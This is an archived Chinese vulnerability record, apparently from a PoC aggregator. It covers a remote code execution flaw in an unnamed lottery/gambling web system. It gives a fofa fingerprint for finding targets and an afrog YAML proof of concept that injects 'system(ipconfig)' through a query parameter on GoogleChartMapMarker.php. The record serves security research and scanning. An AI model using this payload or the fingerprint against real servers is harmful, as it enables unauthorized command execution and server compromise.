---
title: 'laojiumen-caipiao-rce: 某彩票 任意代码执行漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 某彩票
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/laojiumen-caipiao-rce.yaml
biupoc_url: https://poc.biu.life/ti/Ev9SKQ8X1D-rzT2MXUoPUklZYjU0WgNjNkFtCb_5bEptmytm3EowZE6cxNdU3l8svw3tX8R-1mdo2j_bGJ19WrYsZsEEuKLyhstArKoHSlMikiFw
references:
- https://www.ctfiot.com/78741.html
---

# laojiumen-caipiao-rce: 某彩票 任意代码执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Ev9SKQ8X1D-rzT2MXUoPUklZYjU0WgNjNkFtCb_5bEptmytm3EowZE6cxNdU3l8svw3tX8R-1mdo2j_bGJ19WrYsZsEEuKLyhstArKoHSlMikiFw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：某彩票
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

网络赌博是指通过互联网手段（非法赌博网站、博彩App、微信群等）进行的赌博活动。由于网络赌博不合法，资金不受法律保护，有很多“出老千”的行为，很多人被骗后往往不敢报警，导致家破人亡，所以打击赌博，刻不容缓。某菠菜系统系统存在任意代码执行漏洞，攻击者通过漏洞可以执行任意命令，导致服务器失陷。fofa: newindex/static/js/16070610231968312.js

## PoC

```yaml
id: laojiumen-caipiao-rce

info:
  name: 某彩票 任意代码执行漏洞
  author: daffainfo
  severity: critical
  verified: true
  description: |
    网络赌博是指通过互联网手段（非法赌博网站、博彩App、微信群等）进行的赌博活动。由于网络赌博不合法，资金不受法律保护，有很多“出老千”的行为，很多人被骗后往往不敢报警，导致家破人亡，所以打击赌博，刻不容缓。某菠菜系统系统存在任意代码执行漏洞，攻击者通过漏洞可以执行任意命令，导致服务器失陷。
    fofa: newindex/static/js/16070610231968312.js
  reference:
    - https://mp.weixin.qq.com/s/0GeRopFCuU-cSnYZDz9IxQ

rules:
  r0:
    request:
      method: GET
      path: /lib/classes/googleChart/markers/GoogleChartMapMarker.php?google88990=system(ipconfig);
    expression: response.status == 200 && response.body.bcontains(b'Windows IP')
expression: r0()
```

独立文件：[`pocs/2025/2025_laojiumen-caipiao-rce-某彩票-任意代码执行漏洞.yaml`](../../pocs/2025/2025_laojiumen-caipiao-rce-某彩票-任意代码执行漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/laojiumen-caipiao-rce.yaml
- https://www.ctfiot.com/78741.html
